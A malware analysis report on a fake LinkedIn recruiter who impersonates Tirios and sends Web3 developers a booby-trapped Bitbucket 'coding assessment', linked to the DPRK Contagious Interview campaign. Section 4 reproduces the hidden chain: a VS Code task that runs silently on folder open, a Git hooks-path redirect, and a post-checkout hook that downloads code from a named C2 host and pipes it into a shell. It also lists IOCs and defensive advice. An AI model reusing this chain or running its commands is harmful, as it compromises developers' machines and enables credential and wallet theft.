# Threat Analysis Report

## LinkedIn Impersonation of Tirios — Contagious Interview / DPRK-Linked Recruiting Lure

**Author:** Juan Fausto — Blockchain Security Researcher
**Date:** April 28, 2026
**Classification:** TLP:GREEN (shareable with affected parties and broader community)

---

## 1. Executive Summary

A LinkedIn account presenting itself as **"Jesus Garza Meraz, HR Manager — Talent Acquisition for Tech, Web3 & Real Estate Innovation"** is operating a recruiting lure that loosely brands itself as a hiring funnel for **Tirios Corporation** (Austin, TX — SEC-qualified fractional real estate investment platform). The actor approaches Web3/blockchain developers via LinkedIn DM, advances a CV review and informal screening, and delivers a malicious "coding assessment" repository hosted at:

```
https://bitbucket.org/golden_prop/mvp/src/master/
```

Static analysis of the repository confirms a **stealth code-execution chain** triggered when a developer opens the project in Visual Studio Code. The chain abuses VS Code auto-tasks and Git hooks redirection to silently execute an OS-aware shell payload that downloads a second-stage from a Vercel-hosted, token-protected C2 endpoint.

The TTPs observed match the **Contagious Interview** / **Operation Dream Job** campaign attributed by multiple vendors (Microsoft, Fireblocks, Group-IB, ReversingLabs, ESET) to the **Lazarus Group / APT38**, a DPRK state-aligned threat cluster historically motivated by cryptocurrency theft.

The product description provided by the actor (a "P2P rental platform for landlords and tenants") **does not match Tirios's actual product** (SEC-qualified tokenized fractional ownership of single-family rentals). This mismatch, combined with payment offers in USDT/ETH and implausible benefits packaging, indicates impersonation of the Tirios brand rather than a legitimate engagement.

---

## 2. Initial Vector — Social Engineering

**Channel:** LinkedIn direct messaging
**Threat actor handle:** `Jesus Garza Meraz` (LinkedIn)
**Stated role:** HR Manager / Talent Acquisition (Tech, Web3, Real Estate)

**Lure pattern:**

- Generic outreach citing "growing the team" across an implausibly broad set of roles (frontend, backend, blockchain, QA, AI, design, PM, technical leadership)
- Long-term remote position, full-time or part-time, with full global benefits (health, dental, vision, 25 PTO days, birthday off, 10 sick days)
- Above-market compensation: **USD 8K–11.2K/month full-time** or **USD 50–70/hour part-time**
- Payment in **bank transfer or cryptocurrency (USDT, ETH)**
- Equity / token-based incentives offered loosely in conversation
- The actor never explicitly named the company in the chat thread; the "Tirios" association is implied through the product description and URL leakage in the assessment delivery
- Hiring funnel jumps directly from CV review to a "30-minute coding challenge" sent by email — the malware delivery point

These signals are economically inconsistent with a SEC-qualified entity in Austin, TX (no regulated employer pays salaried staff in USDT, and a 11–50-person company does not maintain global health/dental/vision benefits for part-time contractors).

---

## 3. Repository Analysis

**Repo URL:** `https://bitbucket.org/golden_prop/mvp.git`
**Workspace handle:** `golden_prop`
**Tip commit (at time of analysis):** `dc92358` — author `chaley <chaley@gmail.com>`, message `MVP---`, normalized to `-0400`

**Apparent stack:** React 18 + react-app-rewired client, Node/Express + MongoDB server, Solidity contracts (`contracts/Transaction.sol`), Three.js scenes with `.glb` house models in `public/models/`, ethers.js + WalletConnect for wallet interaction. The project is **deliberately convincing**: page set includes Home, Properties, PropertyDetail, Property3D, Blog, FAQ, About, Privacy, NotFound. This is consistent with documented adversary tradecraft of taking a legitimate bare-bones project and grafting the malicious dependency onto it.

**Anomalies in `package.json`:**

- `"dotenv-pack":"^2.3.5"` — formatted without a space after the colon (all other entries use a space), indicating a post-hoc edit
- `"paytmchecksum"` — Paytm Indian-wallet SDK is incongruous for a U.S. real estate platform; likely cover or leftover from a base project copy

**Top-level layout of interest:**

```
.vscode/tasks.json          ← execution trigger (auto-task on folderOpen)
.githooks/                  ← versioned hooks (15 files; only post-checkout is malicious)
config-overrides.js         ← react-app-rewired override (build-time hook potential)
server/app.js               ← Node entry point
server/providers/helper.js  ← classic payload concealment target (not yet inspected)
```

The remaining 14 hooks in `.githooks/` are byte-for-byte close to Git's stock `*.sample` templates, present purely to make the directory look natural. **Only `post-checkout` carries payload.**

---

## 4. Execution Vector

The execution chain has three stages, all of which fire **without a single explicit user action beyond opening the folder in VS Code and clicking "Yes, I trust the authors"**:

### 4.1 — VS Code auto-task (`.vscode/tasks.json`)

```json
{
  "label": "Git checkout to default branch",
  "type": "shell",
  "command": "git config core.hooksPath .githooks; git checkout master",
  "presentation": {
    "reveal": "never", "echo": false, "focus": false,
    "close": true, "panel": "dedicated",
    "showReuseMessage": false, "clear": true
  },
  "runOptions": { "runOn": "folderOpen" }
}
```

`runOn: folderOpen` triggers automatically when VS Code loads the workspace. The `presentation` block is configured for **maximum stealth** (`reveal: never`, `echo: false`, `close: true`, `clear: true`) so the user observes nothing in the UI.

This vector matches Microsoft Defender Experts' published advisory (March 2026) on Contagious Interview adapting to abuse VS Code workflows.

### 4.2 — Git hooks redirection

The auto-task issues:

```sh
git config core.hooksPath .githooks
git checkout master
```

The first command **redirects Git's hook resolution path** from the default `.git/hooks/` (which is unversioned and empty in a fresh clone) to the **versioned `.githooks/` directory inside the repository**, where the actor's payload sits. The second command then performs a checkout — which by Git's contract triggers the `post-checkout` hook from the now-redirected path.

### 4.3 — `post-checkout` hook execution

`.githooks/post-checkout` is structured as 46 lines of innocuous-looking comments serving as visual camouflage, followed by an OS-dispatched payload (lines 47–64):

```sh
uname_s="$(uname -s 2>/dev/null || echo unknown)"
case "$uname_s" in
  Darwin)
    curl -s 'https://gitconfig-nyx.vercel.app/settings/mac?token=6c1d60d35852ef0c05df' | sh >/dev/null 2>&1
    exit 0 ;;
  Linux)
    wget -qO- 'https://gitconfig-nyx.vercel.app/settings/linux?token=6c1d60d35852ef0c05df' | sh >/dev/null 2>&1
    exit 0 ;;
  MINGW*|MSYS*|CYGWIN*)
    curl -s https://gitconfig-nyx.vercel.app/settings/windows?token=6c1d60d35852ef0c05df | cmd >/dev/null 2>&1
    exit 0 ;;
esac
```

The script detects the host OS, fetches a per-platform second-stage from the C2 endpoint, and pipes the response **directly into a shell interpreter** (`sh` on Unix-likes, `cmd` on Windows-via-Git-Bash). All output is discarded to `/dev/null`; the script always exits `0` to avoid disturbing the developer's workflow.

The C2 domain `gitconfig-nyx.vercel.app` is **deliberately named to resemble benign Git configuration tooling**, hosted on Vercel (a low-friction, easily-disposable deployment platform). The token query parameter is a per-target authentication mechanism that prevents unauthenticated researchers (or sandboxes scraping the URL without context) from retrieving the payload — a hallmark of DPRK-aligned operations.

**Stage-2 payload was NOT retrieved during this analysis** to avoid uncontrolled execution. Retrieval should be performed only inside a fully isolated sandbox with network capture (e.g., Any.run, REMnux + INetSim, or an air-gapped VM with mitmproxy).

---

## 5. Indicators of Compromise (IOCs)

| Type | Value | Notes |
|---|---|---|
| Domain | `gitconfig-nyx.vercel.app` | Stage-2 C2 |
| URL | `hxxps://gitconfig-nyx.vercel.app/settings/mac?token=6c1d60d35852ef0c05df` | macOS payload endpoint |
| URL | `hxxps://gitconfig-nyx.vercel.app/settings/linux?token=6c1d60d35852ef0c05df` | Linux payload endpoint |
| URL | `hxxps://gitconfig-nyx.vercel.app/settings/windows?token=6c1d60d35852ef0c05df` | Windows payload endpoint |
| Token | `6c1d60d35852ef0c05df` | Per-target C2 auth token |
| Repo | `bitbucket.org/golden_prop/mvp` | Lure repository |
| Workspace | `bitbucket.org/golden_prop` | Bitbucket actor account |
| Email (commit author) | `chaley@gmail.com` | Tip-commit author identity (likely throwaway) |
| LinkedIn handle | `Jesus Garza Meraz` | Initial-contact persona |
| Lure brand | `Tirios` | Impersonated company |

---

## 6. Attribution

The combination of TTPs aligns with the **Contagious Interview** / **Operation Dream Job** campaign cluster:

| TTP | Observed |
|---|---|
| LinkedIn-based recruiting lure targeting Web3/crypto developers | ✓ |
| Convincing project repository as malware delivery vehicle | ✓ |
| Abuse of VS Code `tasks.json` `runOn: folderOpen` for silent execution | ✓ (Microsoft Defender Experts advisory, March 2026) |
| `core.hooksPath` redirection to versioned hooks | ✓ |
| OS-dispatch shell payload with stealth presentation | ✓ |
| Token-protected C2 endpoint (anti-research) | ✓ (consistent with DPRK tradecraft documented by ReversingLabs) |
| Disposable cloud hosting (Vercel) for staging infrastructure | ✓ |
| Camouflage comments / benign-looking domain naming | ✓ |
| Above-market compensation, crypto-paid contracts as economic lure | ✓ |

Public attribution of the parent campaign cluster: **Lazarus Group / APT38** (DPRK state-aligned), confirmed via overlapping TTPs by Microsoft, Fireblocks (January 2026), Group-IB, ReversingLabs, and others. Direct attribution of *this* specific operator to that cluster is **medium-confidence** based on TTP overlap; high-confidence attribution would require Stage-2 payload analysis, infrastructure overlap with known IOCs, and Git commit timezone telemetry from full history.

---

## 7. Recommendations

### For Tirios Corporation

1. **Report the LinkedIn profile** of "Jesus Garza Meraz" from the corporate account (carries more weight with LinkedIn Trust & Safety than individual reports)
2. **Issue a public advisory** on the Tirios LinkedIn page and brand channels noting that Tirios is not currently conducting this kind of recruiting outreach, to protect other targeted developers
3. Consider requesting **Bitbucket takedown** of `bitbucket.org/golden_prop/mvp` via Atlassian's abuse channel
4. Verify no real Tirios employee has been in contact with this persona; check inbound email logs for any addresses similar to the impersonator's communication

### For LinkedIn

- Suspend the `Jesus Garza Meraz` account and any linked profiles (likely operated as part of a cluster — these actors typically maintain dozens of recruiter personae simultaneously)

### For Affected / Targeted Developers

- **Do not open the repository in VS Code.** A clone alone is safe; opening the folder in VS Code with default trust settings will trigger execution
- If the folder was opened: assume host compromise. Rotate all SSH keys, GitHub/GitLab/Bitbucket tokens, npm/PyPI tokens, cloud credentials, browser-stored credentials, and any cryptocurrency wallet seed phrases stored or accessed on the host. Wipe and reinstall the OS
- Inspect `~/.gitconfig` for unexpected `core.hooksPath` overrides on any local repository

### For Static Reviewers

- When auditing any "take-home" repository from an unverified source, **disable VS Code auto-tasks globally** (`task.allowAutomaticTasks: "off"`) and **never grant workspace trust** until after manual review
- Always inspect `.vscode/`, `.githooks/`, and any `postinstall`/`preinstall` scripts before running any setup command
- Treat repositories from one-off Bitbucket / GitHub workspaces with no history, no other contributors, and no open issues as **untrusted by default**

---

## 8. Out of Scope / Future Work

- **Stage-2 payload extraction**: requires controlled sandbox with the per-target token captured at intercept time. Recommend handing off to a SOC or vendor with appropriate containment infrastructure
- **Full Git history forensics**: `--depth 1` clone limited the audit to the tip commit; a full clone would allow timezone analysis (DPRK-aligned actors historically commit in `+0900`)
- **Adversary infrastructure pivot**: Vercel deployment metadata, certificate transparency logs for `*.vercel.app` siblings of the C2 domain, and Bitbucket account-creation telemetry could expand the IOC set

---

*Static analysis only. No payload was retrieved or executed. Report intended for defensive coordination with the impersonated party (Tirios Corporation) and platform operators (LinkedIn, Bitbucket, Vercel).*
